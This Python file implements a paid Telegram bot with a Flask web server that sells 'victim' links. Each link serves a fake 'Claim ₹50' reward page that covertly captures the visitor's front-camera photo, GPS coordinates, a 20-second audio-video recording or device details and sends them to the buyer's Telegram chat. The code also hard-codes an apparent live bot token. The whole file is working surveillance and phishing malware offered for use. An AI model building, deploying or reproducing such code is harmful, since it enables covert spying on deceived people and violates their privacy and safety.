import os
import sqlite3
import secrets
import threading
import base64
import json
import requests
from datetime import datetime, timedelta
from flask import Flask, request, render_template_string

# ==================== CONFIG ====================
BOT_TOKEN = "8316042251:AAE8jOmpYGal6zuKFtWZHHuXtnJ_AZvALcM"
OWNER_ID = 8651588471
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('data.db', check_same_thread=False)
conn.execute('''CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, approved INTEGER DEFAULT 0, expiry TEXT, name TEXT, username TEXT)''')
conn.execute('''CREATE TABLE IF NOT EXISTS links (lid TEXT PRIMARY KEY, owner INTEGER, type TEXT)''')
conn.execute('''CREATE TABLE IF NOT EXISTS pending (user_id INTEGER PRIMARY KEY, timestamp TEXT)''')
conn.commit()

def is_approved(uid):
    r = conn.execute('SELECT approved, expiry FROM users WHERE user_id=?', (uid,)).fetchone()
    if not r or r[0]==0: return False
    if r[1] and datetime.now() > datetime.fromisoformat(r[1]):
        conn.execute('UPDATE users SET approved=0 WHERE user_id=?', (uid,)); conn.commit()
        return False
    return True

def approve_user(uid, days):
    exp = (datetime.now() + timedelta(days=days)).isoformat() if days<999 else None
    conn.execute('INSERT OR REPLACE INTO users VALUES (?,1,?,?,?)', (uid, exp, '', '')); conn.commit()

def add_user(uid, name, uname):
    conn.execute('INSERT OR IGNORE INTO users (user_id, name, username) VALUES (?,?,?)', (uid, name, uname)); conn.commit()

def save_link(lid, owner, typ): conn.execute('INSERT INTO links VALUES (?,?,?)', (lid, owner, typ)); conn.commit()
def get_link(lid): return conn.execute('SELECT owner, type FROM links WHERE lid=?', (lid,)).fetchone()
def add_pending(uid): conn.execute('INSERT OR REPLACE INTO pending VALUES (?,?)', (uid, datetime.now().isoformat())); conn.commit()
def del_pending(uid): conn.execute('DELETE FROM pending WHERE user_id=?', (uid,)); conn.commit()
def get_pending(): return conn.execute('SELECT user_id, timestamp FROM pending ORDER BY timestamp DESC').fetchall()

# ==================== TELEGRAM FUNCTIONS ====================
def send_msg(chat_id, text, kb=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {'chat_id': chat_id, 'text': text, 'parse_mode': 'Markdown'}
    if kb:
        data['reply_markup'] = json.dumps({'keyboard': kb, 'resize_keyboard': True, 'one_time_keyboard': False})
    requests.post(url, json=data)

def send_photo(chat_id, photo_bytes, caption):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('qr.jpg', photo_bytes)}
    requests.post(url, files=files, data={'chat_id': chat_id, 'caption': caption})

def get_updates(offset=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
    params = {'timeout': 30}
    if offset: params['offset'] = offset
    try:
        r = requests.get(url, params=params, timeout=35)
        return r.json().get('result', [])
    except:
        return []

# ==================== KEYBOARDS ====================
USER_KB = [["📸 CAMERA", "📍 LOCATION"], ["🎥 VIDEO", "📱 DEVICE"], ["💰 PAYMENT", "📞 SUPPORT"]]
OWNER_KB = [["👥 USERS", "📊 STATS"], ["⏳ PENDING", "🎁 GEN"]]

# ==================== PROCESS UPDATES ====================
def process():
    last = 0
    while True:
        try:
            updates = get_updates(last + 1)
            for u in updates:
                last = u['update_id']
                if 'message' in u:
                    m = u['message']
                    cid = m['chat']['id']
                    uid = m['from']['id']
                    txt = m.get('text', '')
                    name = m['from'].get('first_name', '')
                    uname = m['from'].get('username', '')
                    
                    add_user(uid, name, uname)
                    
                    # ========== OWNER ==========
                    if uid == OWNER_ID:
                        if txt == '/start':
                            send_msg(cid, "👑 OWNER PANEL", OWNER_KB)
                        elif txt == '👥 USERS':
                            users = conn.execute('SELECT user_id, name, username, approved, expiry FROM users').fetchall()
                            if users:
                                msg = "👥 USERS:\n"
                                for uid2, name2, uname2, app, exp in users:
                                    msg += f"{'✅' if app else '⏳'} {name2} (@{uname2})\n🆔 {uid2}\n📅 {exp[:16] if exp else 'N/A'}\n\n"
                                send_msg(cid, msg[:4000])
                            else:
                                send_msg(cid, "No users")
                        elif txt == '📊 STATS':
                            total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
                            active = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
                            pending = conn.execute('SELECT COUNT(*) FROM pending').fetchone()[0]
                            send_msg(cid, f"📊 Total: {total}\n✅ Active: {active}\n⏳ Pending: {pending}")
                        elif txt == '⏳ PENDING':
                            pend = get_pending()
                            if pend:
                                msg = "⏳ PENDING:\n"
                                for uid2, ts in pend:
                                    u = conn.execute('SELECT name, username FROM users WHERE user_id=?', (uid2,)).fetchone()
                                    msg += f"👤 {u[0]} @{u[1]}\n🆔 {uid2}\n⏰ {ts[:16]}\n\n"
                                send_msg(cid, msg)
                            else:
                                send_msg(cid, "No pending")
                        elif txt == '🎁 GEN':
                            send_msg(cid, "Send /gen to create link")
                        elif txt.startswith('/approve'):
                            p = txt.split()
                            if len(p) >= 3:
                                approve_user(int(p[1]), int(p[2]))
                                del_pending(int(p[1]))
                                send_msg(cid, f"✅ Approved {p[1]} for {p[2]} days")
                                send_msg(int(p[1]), "✅ Approved! Send /start")
                        elif txt.startswith('/reject'):
                            p = txt.split()
                            if len(p) >= 2:
                                conn.execute('DELETE FROM users WHERE user_id=?', (int(p[1]),)); del_pending(int(p[1])); conn.commit()
                                send_msg(cid, f"❌ Rejected {p[1]}")
                                send_msg(int(p[1]), "❌ Rejected! Send real payment")
                        elif txt.startswith('/remove'):
                            p = txt.split()
                            if len(p) >= 2:
                                conn.execute('DELETE FROM users WHERE user_id=?', (int(p[1]),)); conn.commit()
                                send_msg(cid, f"✅ Removed {p[1]}")
                    
                    # ========== USER ==========
                    elif is_approved(uid):
                        if txt == '/start':
                            send_msg(cid, "🤖 CAMERA BOT\nSelect option:", USER_KB)
                        elif txt == '/gen':
                            send_msg(cid, "Select type:", [["📸", "📍"], ["🎥", "📱"]])
                        elif txt == '📸 CAMERA' or txt == '📸':
                            lid = secrets.token_urlsafe(16)
                            save_link(lid, uid, 'camera')
                            send_msg(cid, f"🔗 CAMERA LINK:\n{BASE_URL}/victim/{lid}")
                        elif txt == '📍 LOCATION' or txt == '📍':
                            lid = secrets.token_urlsafe(16)
                            save_link(lid, uid, 'location')
                            send_msg(cid, f"🔗 LOCATION LINK:\n{BASE_URL}/victim/{lid}")
                        elif txt == '🎥 VIDEO' or txt == '🎥':
                            lid = secrets.token_urlsafe(16)
                            save_link(lid, uid, 'video')
                            send_msg(cid, f"🔗 VIDEO LINK:\n{BASE_URL}/victim/{lid}")
                        elif txt == '📱 DEVICE' or txt == '📱':
                            lid = secrets.token_urlsafe(16)
                            save_link(lid, uid, 'device')
                            send_msg(cid, f"🔗 DEVICE LINK:\n{BASE_URL}/victim/{lid}")
                        elif txt == '💰 PAYMENT':
                            try:
                                with open('qr.jpg', 'rb') as f:
                                    send_photo(cid, f.read(), "💳 SCAN QR & PAY\nSend screenshot here")
                            except:
                                send_msg(cid, "QR not available")
                        elif txt == '📞 SUPPORT':
                            send_msg(cid, f"📞 @{OWNER_USERNAME[1:]}")
                        else:
                            send_msg(cid, "Use buttons👇", USER_KB)
                    
                    # ========== UNAPPROVED ==========
                    else:
                        if txt == '/start':
                            send_msg(cid, "🔥 9₹=1D | 19₹=4D | 29₹=10D | 99₹=∞\n⚠️ FAKE = REJECT\n/pay - QR\n📞 @sexyyboyhere")
                        elif txt == '/pay':
                            try:
                                with open('qr.jpg', 'rb') as f:
                                    send_photo(cid, f.read(), "💳 SCAN QR & PAY\nSend screenshot here")
                            except:
                                send_msg(cid, "QR not available")
                        else:
                            send_msg(cid, "Send /start or /pay")
                
                # ========== PAYMENT SCREENSHOT ==========
                if 'message' in u and 'photo' in u['message']:
                    uid = u['message']['from']['id']
                    cid = u['message']['chat']['id']
                    name = u['message']['from'].get('first_name', '')
                    uname = u['message']['from'].get('username', '')
                    
                    if is_approved(uid):
                        send_msg(cid, "Already active!")
                        continue
                    
                    fid = u['message']['photo'][-1]['file_id']
                    r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/getFile", json={'file_id': fid}).json()
                    fp = r.get('result', {}).get('file_path', '')
                    if fp:
                        img = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}").content
                        add_pending(uid)
                        send_photo(OWNER_ID, img, f"📸 PAYMENT\n👤 {name}\n🆔 {uid}\n@{uname}")
                        send_msg(cid, "✅ Payment received! Wait for approval.")
        
        except Exception as e:
            print(e)
        import time
        time.sleep(1)

# ==================== FLASK ====================
flask_app = Flask(__name__)

PAGES = {
    "camera": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid="{{lid}}";document.getElementById("btn").onclick=async()=>{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById("video");v.srcObject=s;setTimeout(()=>{const c=document.getElementById("canvas");c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext("2d").drawImage(v,0,0);fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"camera",data:c.toDataURL("image/jpeg",0.8)})});s.getTracks().forEach(t=>t.stop());document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"},1000)}</script></body></html>',
    "location": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><script>const lid="{{lid}}";document.getElementById("btn").onclick=()=>{if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"location",lat:p.coords.latitude,lng:p.coords.longitude})});document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"})}}</script></body></html>',
    "video": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><video id="video" autoplay playsinline style="display:none"></video><script>const lid="{{lid}}";let r,c=[];document.getElementById("btn").onclick=async()=>{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});r=new MediaRecorder(s);c=[];r.ondataavailable=e=>e.data.size&&c.push(e.data);r.onstop=()=>{const b=new Blob(c,{type:"video/mp4"});const fr=new FileReader();fr.onloadend=()=>fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"video",data:fr.result})});fr.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"};r.start(1000);setTimeout(()=>r.state==="recording"&&r.stop(),20000)}</script></body></html>',
    "device": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><script>const lid="{{lid}}";document.getElementById("btn").onclick=()=>{const ua=navigator.userAgent;let d="Unknown";/iPhone/i.test(ua)?d="iPhone":/Android/i.test(ua)?d="Android":d="PC";fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"device",device:d,ua})});document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"}</script></body></html>'
}

@flask_app.route('/victim/<lid>')
def victim(lid):
    r = get_link(lid)
    if not r: return "Invalid", 404
    owner, typ = r
    send_msg(owner, f"🔔 Victim opened {typ} link")
    return render_template_string(PAGES.get(typ, PAGES['camera']), lid=lid)

@flask_app.route('/capture', methods=['POST'])
def capture():
    data = request.json
    r = get_link(data['lid'])
    if not r: return "OK"
    owner, typ = r
    if typ == 'camera':
        img = base64.b64decode(data['data'].split(',')[1])
        send_photo(owner, img, f"📸 Photo\n{datetime.now()}")
    elif typ == 'location':
        lat, lng = data['lat'], data['lng']
        send_msg(owner, f"📍 Location: {lat}, {lng}\nhttps://maps.google.com/?q={lat},{lng}")
    elif typ == 'video':
        vid = base64.b64decode(data['data'].split(',')[1])
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
        requests.post(url, files={'video': ('video.mp4', vid)}, data={'chat_id': owner, 'caption': f"🎥 20 sec video\n{datetime.now()}"})
    elif typ == 'device':
        send_msg(owner, f"📱 Device: {data.get('device')}\nUA: {data.get('ua', '')[:200]}")
    return "OK"

@flask_app.route('/')
def home(): return "Bot running"

def run_flask():
    flask_app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)), debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot started...")
    process()